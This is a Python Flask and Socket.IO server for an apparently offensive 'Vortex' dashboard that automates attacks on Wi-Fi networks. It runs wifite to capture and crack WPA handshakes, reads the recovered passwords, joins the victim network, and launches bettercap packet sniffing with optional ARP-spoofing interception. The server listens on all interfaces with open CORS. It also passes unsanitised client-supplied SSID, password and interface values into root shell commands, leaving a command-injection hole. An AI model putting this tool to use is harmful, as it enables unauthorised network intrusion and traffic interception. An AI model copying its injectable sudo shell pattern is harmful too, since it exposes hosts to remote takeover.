#!/usr/bin/env python3
"""
Vortex Framework — Web Dashboard Backend
Express-like Flask server with Socket.IO for real-time shell control.

Spawns vortex shell scripts as sub-processes and streams output to the browser.
"""

import os
import sys
import json
import signal
import subprocess
import threading
import re
import time
from pathlib import Path

from flask import Flask, render_template, send_from_directory, jsonify, request
from flask_socketio import SocketIO, emit

# Bettercap independent module backend
from bettercap_api import register_bettercap_events

# ---------------------------------------------------------------------------
# App setup
# ---------------------------------------------------------------------------
BASE_DIR = Path(__file__).resolve().parent.parent  # vortex-framework/
WEB_DIR = Path(__file__).resolve().parent           # vortex-framework/web/
MODULES_DIR = BASE_DIR / "modules"
WORKSPACE_DIR = BASE_DIR / "workspace"
LOGS_DIR = WORKSPACE_DIR / "logs"
HS_DIR = WORKSPACE_DIR / "handshakes"

app = Flask(__name__, static_folder="public", template_folder="public")
app.config["SECRET_KEY"] = "vortex-framework-dev"
socketio = SocketIO(app, cors_allowed_origins="*", async_mode="threading")

# ---------------------------------------------------------------------------
# Global state
# ---------------------------------------------------------------------------
state = {
    "stage": 0,          # 0=idle, 1=env_check, 2=wifite, 3=connecting, 4=bettercap
    "interfaces": [],
    "selected_iface": None,
    "monitor_iface": None,
    "networks": [],
    "target_ssid": None,
    "target_pass": None,
    "connected_ip": None,
    "bettercap_strategy": None,
    "process": None,     # active subprocess
    "running": False,
}

STRIP_ANSI = re.compile(r'\x1B\[[0-9;]*[mKHJG]')

def clean(text):
    """Strip ANSI escape codes for web display."""
    return STRIP_ANSI.sub('', text)


# ---------------------------------------------------------------------------
# Routes
# ---------------------------------------------------------------------------
@app.route("/")
def index():
    return send_from_directory("public", "index.html")

@app.route("/bettercap")
def bettercap_dashboard():
    """Serve the independent bettercap operations dashboard."""
    return send_from_directory("public", "bettercap.html")

@app.route("/css/<path:path>")
def css(path):
    return send_from_directory("public/css", path)

@app.route("/js/<path:path>")
def js(path):
    return send_from_directory("public/js", path)

@app.route("/api/state")
def get_state():
    """Return current framework state (sans subprocess handle)."""
    safe = {k: v for k, v in state.items() if k != "process"}
    return jsonify(safe)


# ---------------------------------------------------------------------------
# Socket.IO — Real-time command bridge
# ---------------------------------------------------------------------------

def stream_output(proc, stage_name):
    """Read a subprocess stdout line-by-line and emit to all clients."""
    try:
        for line in iter(proc.stdout.readline, ''):
            if not line:
                break
            socketio.emit("terminal_output", {
                "stage": stage_name,
                "line": line.rstrip('\n'),
                "clean": clean(line.rstrip('\n')),
            })
        proc.wait()
        socketio.emit("stage_complete", {
            "stage": stage_name,
            "exit_code": proc.returncode,
        })
    except Exception as e:
        socketio.emit("terminal_output", {
            "stage": stage_name,
            "line": f"[error] {e}",
            "clean": f"[error] {e}",
        })


def run_shell(cmd, stage_name, cwd=None):
    """Spawn a shell command, stream output, track in state."""
    if state["process"] and state["process"].poll() is None:
        state["process"].terminate()
        time.sleep(0.5)

    socketio.emit("terminal_output", {
        "stage": stage_name,
        "line": f"$ {cmd}",
        "clean": f"$ {cmd}",
    })

    proc = subprocess.Popen(
        cmd, shell=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        stdin=subprocess.PIPE,
        text=True,
        cwd=cwd or str(BASE_DIR),
        bufsize=1,
    )
    state["process"] = proc

    t = threading.Thread(target=stream_output, args=(proc, stage_name), daemon=True)
    t.start()
    return proc


@socketio.on("connect")
def on_connect():
    safe = {k: v for k, v in state.items() if k != "process"}
    emit("state_update", safe)
    emit("terminal_output", {
        "stage": "system",
        "line": "[+] Connected to Vortex Dashboard",
        "clean": "[+] Connected to Vortex Dashboard",
    })


# --- Stage 1: Environment Check ---
@socketio.on("run_env_check")
def run_env_check():
    state["stage"] = 1
    state["running"] = True
    socketio.emit("stage_start", {"stage": "env_check"})

    # Check dependencies
    tools = ["wifite", "bettercap", "nmcli", "iw", "airmon-ng"]
    results = {}
    for tool in tools:
        ret = os.system(f"which {tool} > /dev/null 2>&1")
        results[tool] = ret == 0
        status = "✓" if ret == 0 else "✗ MISSING"
        socketio.emit("terminal_output", {
            "stage": "env_check",
            "line": f"  [{status}] {tool}",
            "clean": f"  [{status}] {tool}",
        })

    socketio.emit("dep_check_result", results)

    # Detect wireless interfaces
    try:
        iw_out = subprocess.check_output(
            "iw dev 2>/dev/null | awk '$1==\"Interface\" {print $2}'",
            shell=True, text=True
        ).strip()
        ifaces = [i for i in iw_out.split('\n') if i]
    except Exception:
        ifaces = []

    state["interfaces"] = ifaces
    socketio.emit("interfaces_found", {"interfaces": ifaces})

    if ifaces:
        socketio.emit("terminal_output", {
            "stage": "env_check",
            "line": f"  [+] Wireless interfaces: {', '.join(ifaces)}",
            "clean": f"  [+] Wireless interfaces: {', '.join(ifaces)}",
        })
    else:
        socketio.emit("terminal_output", {
            "stage": "env_check",
            "line": "  [-] No wireless interfaces detected",
            "clean": "  [-] No wireless interfaces detected",
        })

    state["running"] = False
    socketio.emit("stage_complete", {"stage": "env_check", "exit_code": 0})


# --- Stage 2: Interface selection + Wifite ---
@socketio.on("select_interface")
def select_interface(data):
    state["selected_iface"] = data.get("iface", "")
    socketio.emit("terminal_output", {
        "stage": "system",
        "line": f"  [+] Interface selected: {state['selected_iface']}",
        "clean": f"  [+] Interface selected: {state['selected_iface']}",
    })
    socketio.emit("state_update", {k: v for k, v in state.items() if k != "process"})


@socketio.on("scan_networks")
def scan_networks():
    """Use nmcli to scan and return network list for the UI table."""
    iface = state.get("selected_iface", "")
    if not iface:
        socketio.emit("terminal_output", {
            "stage": "scan",
            "line": "[-] No interface selected",
            "clean": "[-] No interface selected",
        })
        return

    socketio.emit("stage_start", {"stage": "scan"})
    socketio.emit("terminal_output", {
        "stage": "scan",
        "line": f"[*] Scanning networks on {iface}...",
        "clean": f"[*] Scanning networks on {iface}...",
    })

    try:
        subprocess.run(
            f"nmcli dev wifi rescan ifname {iface}",
            shell=True, capture_output=True, timeout=10
        )
        time.sleep(2)
        result = subprocess.run(
            f"nmcli -t -f SSID,BSSID,CHAN,SIGNAL,SECURITY dev wifi list ifname {iface}",
            shell=True, capture_output=True, text=True, timeout=10
        )
        lines = result.stdout.strip().split('\n')
        networks = []
        for line in lines:
            if not line:
                continue
            # nmcli -t format has colons — BSSID contains colons so parse carefully
            # Find the MAC address first
            mac_match = re.search(r'([0-9A-Fa-f]{2}\\?:){5}[0-9A-Fa-f]{2}', line)
            if not mac_match:
                # Try simpler split
                parts = line.split(':')
                if len(parts) >= 5:
                    networks.append({
                        "ssid": parts[0] or "<hidden>",
                        "bssid": ':'.join(parts[1:7]),
                        "channel": parts[7] if len(parts) > 7 else "?",
                        "signal": parts[8] if len(parts) > 8 else "?",
                        "security": ':'.join(parts[9:]) if len(parts) > 9 else "OPN",
                    })
            else:
                raw_bssid = mac_match.group(0)
                bssid = raw_bssid.replace('\\', '')
                idx = line.index(raw_bssid)
                # Unescape any colons in the SSID
                ssid = line[:idx].rstrip(':').replace('\\:', ':') or "<hidden>"
                rest = line[idx + len(raw_bssid):].lstrip(':')
                rest_parts = rest.split(':')
                networks.append({
                    "ssid": ssid,
                    "bssid": bssid,
                    "channel": rest_parts[0] if len(rest_parts) > 0 else "?",
                    "signal": rest_parts[1] if len(rest_parts) > 1 else "?",
                    "security": ':'.join(rest_parts[2:]) if len(rest_parts) > 2 else "OPN",
                })

        state["networks"] = networks
        socketio.emit("networks_found", {"networks": networks})
        socketio.emit("terminal_output", {
            "stage": "scan",
            "line": f"[+] Found {len(networks)} network(s)",
            "clean": f"[+] Found {len(networks)} network(s)",
        })
    except Exception as e:
        socketio.emit("terminal_output", {
            "stage": "scan",
            "line": f"[-] Scan error: {e}",
            "clean": f"[-] Scan error: {e}",
        })


@socketio.on("run_wifite")
def run_wifite():
    """Launch full wifite attack via the shell module."""
    iface = state.get("selected_iface", "")
    if not iface:
        return

    state["stage"] = 2
    state["running"] = True
    socketio.emit("stage_start", {"stage": "wifite"})

    os.makedirs(str(HS_DIR), exist_ok=True)
    os.makedirs(str(LOGS_DIR), exist_ok=True)

    # Build the command using our shell module's logic inline
    cmd = f"""
        sudo bash -c '
            export ORIGINAL_IFACE="{iface}"
            airmon-ng check kill 2>/dev/null
            systemctl stop NetworkManager 2>/dev/null
            sleep 1
            airmon-ng start {iface} 2>&1
            MON_IF=$(iw dev 2>/dev/null | awk "\\$1==\\"Interface\\" && \\$2~/mon/{{print \\$2}}" | head -1)
            if [ -z "$MON_IF" ]; then MON_IF="{iface}mon"; fi
            echo "MONITOR_IFACE=$MON_IF"
            cd {WORKSPACE_DIR}
            wifite -i $MON_IF --hs-dir {HS_DIR} --kill 2>&1
            EXIT_CODE=$?
            echo "WIFITE_EXIT_CODE=$EXIT_CODE"
            airmon-ng stop $MON_IF 2>/dev/null
            ip link set {iface} down 2>/dev/null
            iw dev {iface} set type managed 2>/dev/null
            ip link set {iface} up 2>/dev/null
            systemctl restart NetworkManager 2>/dev/null
            echo "INTERFACE_RESTORED={iface}"
        '
    """
    proc = run_shell(cmd.strip(), "wifite")

    def monitor_wifite():
        proc.wait()
        state["running"] = False
        # Check cracked.txt
        cracked_file = WORKSPACE_DIR / "cracked.txt"
        if cracked_file.exists():
            content = cracked_file.read_text().strip()
            lines = content.split('\n')
            if len(lines) > 1:
                last = lines[-1].split(',')
                if len(last) >= 5 and last[4]:
                    state["target_ssid"] = last[2].strip()
                    state["target_pass"] = last[4].strip()
                    socketio.emit("credentials_found", {
                        "ssid": state["target_ssid"],
                        "password": state["target_pass"],
                    })
        socketio.emit("state_update", {k: v for k, v in state.items() if k != "process"})

    threading.Thread(target=monitor_wifite, daemon=True).start()


# --- Stage 3: Connect to network ---
@socketio.on("set_credentials")
def set_credentials(data):
    state["target_ssid"] = data.get("ssid", "")
    state["target_pass"] = data.get("password", "")
    socketio.emit("state_update", {k: v for k, v in state.items() if k != "process"})


@socketio.on("connect_network")
def connect_network():
    iface = state.get("selected_iface", "")
    ssid = state.get("target_ssid", "")
    psk = state.get("target_pass", "")

    if not all([iface, ssid, psk]):
        socketio.emit("terminal_output", {
            "stage": "connect",
            "line": "[-] Missing interface, SSID, or password",
            "clean": "[-] Missing interface, SSID, or password",
        })
        return

    state["stage"] = 3
    state["running"] = True
    socketio.emit("stage_start", {"stage": "connect"})

    cmd = f"""sudo bash -c '
        nmcli dev wifi rescan ifname {iface} 2>/dev/null
        sleep 2
        nmcli dev wifi connect "{ssid}" password "{psk}" ifname {iface} 2>&1
        if [ $? -eq 0 ]; then
            sleep 3
            IP=$(ip -4 addr show dev {iface} 2>/dev/null | awk "/inet /{{print \\$2}}" | cut -d/ -f1 | head -1)
            echo "ASSIGNED_IP=$IP"
            echo "CONNECTION_SUCCESS"
        else
            echo "CONNECTION_FAILED"
        fi
    '"""

    proc = run_shell(cmd.strip(), "connect")

    def monitor_connect():
        proc.wait()
        state["running"] = False
        # Try to grab IP
        try:
            ip_out = subprocess.check_output(
                f"ip -4 addr show dev {iface} 2>/dev/null | awk '/inet /{{print $2}}' | cut -d/ -f1 | head -1",
                shell=True, text=True
            ).strip()
            if ip_out:
                state["connected_ip"] = ip_out
                socketio.emit("connection_established", {"ip": ip_out, "ssid": ssid})
        except Exception:
            pass
        socketio.emit("state_update", {k: v for k, v in state.items() if k != "process"})

    threading.Thread(target=monitor_connect, daemon=True).start()


# --- Stage 4: Bettercap ---
@socketio.on("run_bettercap")
def run_bettercap(data):
    strategy = data.get("strategy", 1)
    iface = state.get("selected_iface", "")
    if not iface:
        return

    state["stage"] = 4
    state["running"] = True
    state["bettercap_strategy"] = strategy
    socketio.emit("stage_start", {"stage": "bettercap"})

    os.makedirs(str(LOGS_DIR), exist_ok=True)

    caplet_lines = [
        "events.ignore net.probe",
        "events.ignore endpoint.lost",
        "net.probe on",
        f"set net.sniff.output {LOGS_DIR}/vortex_capture.pcap",
        "set net.sniff.verbose false",
        "net.sniff on",
        "set net.sniff.regexp .*",
    ]
    if strategy == 2:
        caplet_lines += [
            "set arp.spoof.fullduplex true",
            "set arp.spoof.internal true",
            "arp.spoof on",
        ]

    caplet_path = "/tmp/vortex_runtime.cap"
    with open(caplet_path, 'w') as f:
        f.write('\n'.join(caplet_lines) + '\n')

    cmd = f"sudo bettercap -iface {iface} -caplet {caplet_path} 2>&1"
    run_shell(cmd, "bettercap")


# --- Controls ---
@socketio.on("send_input")
def send_input(data):
    """Send text input to the active subprocess (e.g., wifite target selection)."""
    text = data.get("text", "")
    if state["process"] and state["process"].poll() is None:
        try:
            state["process"].stdin.write(text + "\n")
            state["process"].stdin.flush()
            socketio.emit("terminal_output", {
                "stage": "input",
                "line": f"> {text}",
                "clean": f"> {text}",
            })
        except Exception as e:
            socketio.emit("terminal_output", {
                "stage": "input",
                "line": f"[-] Input error: {e}",
                "clean": f"[-] Input error: {e}",
            })


@socketio.on("stop_process")
def stop_process():
    """Kill the active subprocess and restore interface."""
    if state["process"] and state["process"].poll() is None:
        state["process"].terminate()
        time.sleep(1)
        if state["process"].poll() is None:
            state["process"].kill()

    # Always try to restore the interface
    iface = state.get("selected_iface", "")
    if iface:
        subprocess.run(
            f"sudo bash -c 'airmon-ng stop {iface}mon 2>/dev/null; "
            f"ip link set {iface} down 2>/dev/null; "
            f"iw dev {iface} set type managed 2>/dev/null; "
            f"ip link set {iface} up 2>/dev/null; "
            f"systemctl restart NetworkManager 2>/dev/null'",
            shell=True, capture_output=True
        )
        socketio.emit("terminal_output", {
            "stage": "system",
            "line": f"[+] Interface {iface} restored to managed mode",
            "clean": f"[+] Interface {iface} restored to managed mode",
        })

    state["running"] = False
    state["stage"] = 0
    socketio.emit("state_update", {k: v for k, v in state.items() if k != "process"})


@socketio.on("full_reset")
def full_reset():
    """Hard reset — kill everything, restore interface, clear state."""
    stop_process()
    state.update({
        "stage": 0,
        "networks": [],
        "target_ssid": None,
        "target_pass": None,
        "connected_ip": None,
        "bettercap_strategy": None,
        "running": False,
    })
    socketio.emit("state_update", {k: v for k, v in state.items() if k != "process"})


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
if __name__ == "__main__":
    os.makedirs(str(WORKSPACE_DIR), exist_ok=True)
    os.makedirs(str(LOGS_DIR), exist_ok=True)
    os.makedirs(str(HS_DIR), exist_ok=True)

    # Register independent bettercap module events
    register_bettercap_events(socketio)

    print(f"\n🌪️  Vortex Web Dashboard")
    print(f"   http://localhost:1337")
    print(f"   http://localhost:1337/bettercap  ← Bettercap Operations Center\n")
    print(f"   Base dir  : {BASE_DIR}")
    print(f"   Workspace : {WORKSPACE_DIR}\n")

    socketio.run(app, host="0.0.0.0", port=1337, debug=False, allow_unsafe_werkzeug=True)
